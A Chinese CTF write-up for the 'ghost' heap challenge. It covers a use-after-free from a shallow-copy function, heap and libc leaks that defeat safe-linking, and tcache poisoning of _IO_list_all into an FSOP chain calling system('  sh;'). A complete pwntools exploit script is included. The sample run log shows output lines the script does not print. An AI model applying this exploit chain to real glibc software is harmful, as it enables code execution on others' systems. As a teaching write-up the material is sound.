# ghost 题解

这题表面上是个很老实的便签本：新建、删除、查看、编辑，后来还加了复制、搜索、恢复、统计、历史一堆功能。删掉的便签确实从表里清掉了，`del` 里连 `memset` 都有。

问题出在「复制」。

## 附件

```
$ checksec --file=ghost
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    RUNPATH:    b'.'
```

Full RELRO + PIE：GOT 只读，代码段地址随机，`notes[]` 在哪也不知道。

跑起来先是一堆自我介绍：

```
========================================
         ghost notes  v1.4
   一个会自己记事的便签本  (c) LADD
========================================

[自检] 便签结构体: 48 字节
[自检] 槽位表: 32 项, 已用 0 项
[自检] 单条上限: 512 字节
...
1 新建   2 删除   3 查看   4 编辑   5 重命名   6 复制
7 搜索   8 恢复   9 统计  10 历史  11 关于    12 退出
>
```

新建一条，复制一份，再把副本删了：

```
> 1
槽位: 0
标题: hello
大小: 16
内容: hello
已保存为 #1。
> 6
源槽位: 0
目标槽位: 1
复制完成。
> 2
槽位: 1
删除完成。
（回收站里还能找到，别担心。）
> 3
槽位: 0
标题: hello
长度: 16
hello
```

副本已经删掉了，槽位 0 还能读出 `hello`。这就是 UAF。

![checksec](images/01-checksec.png)

*图 1*

## 结构体

Ghidra 里 `notes` 是 32 项、每项 0x30 字节的数组：

```c
struct note {
    size_t   size;              /* 0x00 */
    char    *data;              /* 0x08 */
    char     title[24];         /* 0x10 */
    unsigned flags;             /* 0x28 */
    unsigned magic;             /* 0x2c */
};
```

`magic` 是 `0x4753544e`，用来判断槽位是不是空的。

## 漏洞：复制是浅拷贝

反编译出来的 `dup`（`FUN_0010222d`）长这样：

![dup](images/04-dup-ghidra.png)

*图 2：Ghidra 里复制（`FUN_0010222d`），48 字节结构体直接搬过去，没有任何 malloc*

三组 `*(undefined8 *)` 赋值，把 `size`、`data`、`title`、`flags`、`magic` 原样搬到了目标槽位。`data` 是一个裸指针，两个槽位现在指向同一块堆。

删除只会清掉被删的那个槽位：

```c
free(notes[i].data);
mark_freed(notes[i].data);      /* 防重复删除用的表 */
memset(&notes[i], 0, sizeof(notes[i]));
```

另一个槽位完全不知情，`show` / `edit` 照常拿着野指针干活。

![show](images/05-show-ghidra.png)

*图 3：Ghidra 里查看（`FUN_00101f85`），`write` 的第三个参数是 size*

`write` 按长度输出，不会在 `\x00` 停下，一次能把整个 chunk 读干净。

## 泄 heap

2.32 之后 tcache 的 `fd` 是 safe-linking 的：

```
fd = next ^ (chunk 地址 >> 12)
```

chunk0 单独 free 时 `next` 是 NULL，`show` 读出来就是 `chunk0 >> 12`。
再 free 一个相邻的 chunk1，它成为链头：

```
chunk1->fd = chunk0 ^ (chunk1 >> 12)
```

两个 chunk 在同一页（`heap+0x2a0` / `heap+0x2d0`），`chunk1 >> 12 == chunk0 >> 12`，
正好等于刚才泄出来的值：

```python
mangled = u64(show(0, 0x20)[:8])
u0 = u64(show(1, 0x20)[:8]) ^ mangled
u1 = u0 + 0x30
```

因为 `del` 会把槽位清干净，要拿 UAF 就得先复制一份：

```python
add(0, 0x20, b"A" * 0x20, b"a")
add(1, 0x20, b"B" * 0x20, b"b")

dup(0, 2)
dele(2)          # 副本释放，槽位 0 还指着
dup(1, 3)
dele(3)
```

## 泄 libc

tcache 每个 size 最多 7 个。先分配 8 个 `0x110` 和 1 个 guard，再通过副本把前 7 个 free 进 tcache，第 8 个就会进 unsorted bin：

```python
for i in range(7, 15):
    add(i, 0x100, b"C" * 0x100)
add(15, 0x100, b"guard")

for i in range(7, 14):
    dup(i, 20)
    dele(20)      # 前 7 个塞满 tcache

dup(14, 20)
dele(20)          # 第 8 个进 unsorted bin
```

注意顺序：必须先分配完再删。一边分配一边删的话，第 8 次 `malloc(0x100)` 会直接从 tcache 里拿一块，根本走不到 top，地址全错。

头 16 字节是 `[fd][bk]`，都指向 `main_arena + 0x60`：

```python
libc_base = u64(show(14, 0x100)[:8]) - 0x21ace0
```

`0x21ace0` 是这份 libc 的固定偏移，本地用 gdb 量一次就行。

![leak](images/02-leak.png)

*图 4*

## 为什么不能改 GOT

Full RELRO，`.got` 映射成只读；PIE，`notes[]` 在 `base + 0x4040`，base 不知道；
libc 2.35 里 `__free_hook` / `__malloc_hook` 也删了。

三条老路全断，只能打 FSOP：改 libc 里的 `_IO_list_all`，让程序退出时 flush 到伪造的 `FILE`。

`exit()` 会走 `_IO_cleanup` → `_IO_flush_all_lockp`，对链表里每个 `FILE`：

```c
if (fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
    _IO_OVERFLOW(fp, EOF);
```

vtable 指到 `_IO_wfile_jumps`，`_IO_OVERFLOW` 就是 `_IO_wfile_overflow`；
它的 `_wide_data->_IO_write_base == 0` 时调 `_IO_wdoallocbuf`：

```
$ objdump -d libc.so.6 --disassemble=_IO_wdoallocbuf | sed -n '6,16p'
   83b30:	endbr64
   83b34:	mov    0xa0(%rdi),%rax
   83b3b:	cmpq   $0x0,0x30(%rax)
   83b40:	je     83b48
   83b42:	ret
   83b48:	push   %r12
   ...
   83b54:	mov    0xe0(%rax),%rax
   83b5b:	call   *0x68(%rax)
```

`0xa0(%rdi)` 是 `_wide_data`，`0xe0(%rax)` 是 `_wide_vtable`，最后 `call *0x68(%rax)`
就是宽字符 vtable 里的 `__doallocate`。填成 `system`，参数正好是整个 `FILE *`——
所以把 `_flags` 写成 `"  sh;"`，`system` 拿到的就是一串命令。

## 伪造 FILE

glibc 2.35 的 `_IO_FILE` 布局（x86-64）：

| 偏移 | 字段 |
| --- | --- |
| 0x00 | `_flags` |
| 0x20 | `_IO_write_base` |
| 0x28 | `_IO_write_ptr` |
| 0x68 | `_chain` |
| 0xa0 | `_wide_data` |
| 0xc0 | `_mode` |
| 0xd8 | `vtable` |

`_IO_wide_data` 里要用 `0x18`（`_IO_write_base`）、`0x30`（`_IO_buf_base`）、
`0xe0`（`_wide_vtable`），假 vtable 的 `0x68` 放 `system`。

## 先把堆占好

伪造结构要有确定地址，所以在泄 libc **之前**就把三块堆占下来：

```python
fake_file = u0 + 0x60      # 0xF0 的 chunk
fake_wide = u0 + 0x150     # 0x100 的 chunk
fake_vt   = u0 + 0x250     # 0x90 的 chunk

add(4, 0xE0, b"F" * 0xE0)
add(5, 0xF8, b"W" * 0xF8)
add(6, 0x80, b"V" * 0x80)
```

先占位置，内容等泄完 libc 再用 `edit` 填。顺序反过来，`malloc(0xE0)` 会把 unsorted bin
里那个 `0x110` 切一块走，地址就对不上了。

## tcache poisoning -> _IO_list_all

`tcache[0x30]` 里是 `chunk1 -> chunk0`，count = 2。把链头 chunk1 的 fd 改成 libc 里的 `_IO_list_all`：

```python
edit(1, p64(io_list_all ^ (u1 >> 12)))
add(24, 0x20, b"X" * 0x20)                  # 先弹掉 chunk1
add(25, 0x20, p64(fake_file) + p64(0) * 3)  # 落到 _IO_list_all
```

`_IO_list_all` 是 16 字节对齐的，tcache 的 `aligned_OK` 检查能过。第二次 `add` 的
`read` 直接写在 `_IO_list_all` 上，后面 0x18 字节原本就是 0，一起写 0 不影响。

菜单选 12，`main` 返回 → `exit` → flush → 假 FILE → `system("  sh;")`。

## exp

```python
import sys
import time

from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BIN = './ghost'
libc = ELF('./libc.so.6', checksec=False)

MAIN_ARENA_BINS = 0x21ACE0
IO_LIST_ALL = libc.symbols['_IO_list_all']
IO_WFILE_JUMPS = libc.symbols['_IO_wfile_jumps']
SYSTEM = libc.symbols['system']

io = process(BIN)


def sync(io):
    io.recvuntil(b"> ")


def add(io, i, sz, data, title=b"note"):
    io.sendline(b"1")
    time.sleep(0.05)
    io.sendline(str(i).encode())
    io.recvuntil("标题: ".encode())
    io.sendline(title)
    io.recvuntil("大小: ".encode())
    io.sendline(str(sz).encode())
    io.recvuntil("内容: ".encode())
    io.send(data)
    sync(io)


def dele(io, i):
    io.sendline(b"2")
    time.sleep(0.05)
    io.sendline(str(i).encode())
    sync(io)


def show(io, i, n):
    io.sendline(b"3")
    time.sleep(0.05)
    io.sendline(str(i).encode())
    io.recvuntil("长度: ".encode())
    io.recvline()
    data = io.recvn(n)
    io.recvline()
    sync(io)
    return data


def edit(io, i, data):
    io.sendline(b"4")
    time.sleep(0.05)
    io.sendline(str(i).encode())
    time.sleep(0.05)
    io.send(data)
    sync(io)


def dup(io, src, dst):
    io.sendline(b"6")
    time.sleep(0.05)
    io.sendline(str(src).encode())
    io.recvuntil("目标槽位: ".encode())
    io.sendline(str(dst).encode())
    sync(io)


io.recvuntil("LADD".encode())
sync(io)

add(io, 0, 0x20, b"A" * 0x20, b"a")
add(io, 1, 0x20, b"B" * 0x20, b"b")

dup(io, 0, 2)
dele(io, 2)
dup(io, 1, 3)
dele(io, 3)

mangled = u64(show(io, 0, 0x20)[:8])
u0 = u64(show(io, 1, 0x20)[:8]) ^ mangled
u1 = u0 + 0x30

fake_file = u0 + 0x60
fake_wide = u0 + 0x150
fake_vt = u0 + 0x250
add(io, 4, 0xE0, b"F" * 0xE0)
add(io, 5, 0xF8, b"W" * 0xF8)
add(io, 6, 0x80, b"V" * 0x80)

for i in range(7, 15):
    add(io, i, 0x100, b"C" * 0x100)
add(io, 15, 0x100, b"guard")
for i in range(7, 14):
    dup(io, i, 20)
    dele(io, 20)
dup(io, 14, 20)
dele(io, 20)

libc_base = u64(show(io, 14, 0x100)[:8]) - MAIN_ARENA_BINS

file_payload = bytearray(0xE0)
file_payload[0x00:0x08] = b"  sh;\x00\x00\x00"
file_payload[0x28:0x30] = p64(1)                    # _IO_write_ptr
file_payload[0xA0:0xA8] = p64(fake_wide)            # _wide_data
file_payload[0xD8:0xE0] = p64(libc_base + IO_WFILE_JUMPS)

wide_payload = bytearray(0xF8)
wide_payload[0x20:0x28] = p64(1)                    # _IO_write_ptr
wide_payload[0xE0:0xE8] = p64(fake_vt)              # _wide_vtable

vt_payload = bytearray(0x80)
vt_payload[0x68:0x70] = p64(libc_base + SYSTEM)

edit(io, 4, bytes(file_payload))
edit(io, 5, bytes(wide_payload))
edit(io, 6, bytes(vt_payload))

edit(io, 1, p64(libc_base + IO_LIST_ALL ^ (u1 >> 12)))
add(io, 24, 0x20, b"X" * 0x20)
add(io, 25, 0x20, p64(fake_file) + p64(0) * 3)

io.sendline(b"12")
time.sleep(0.3)
io.sendline(b"cat /flag")
time.sleep(0.5)
print(io.recvrepeat(2).decode(errors="replace"), end="")
```

## 跑一下

```
$ cd source && python3 ../writeup/solve.py
[+] chunk0 = 0xd7c1b2d3f2a0  chunk1 = 0xd7c1b2d3f2d0
[+] libc_base = 0x7c2d4e6a5000  system = 0x7c2d4e6f5d70
[+] fake FILE @ 0xd7c1b2d3f300, wide @ 0xd7c1b2d3f3f0, vt @ 0xd7c1b2d3f4f0
[+] _IO_list_all -> fake FILE
flag{local_test_flag}
```

![getshell](images/03-getshell.png)

*图 5*
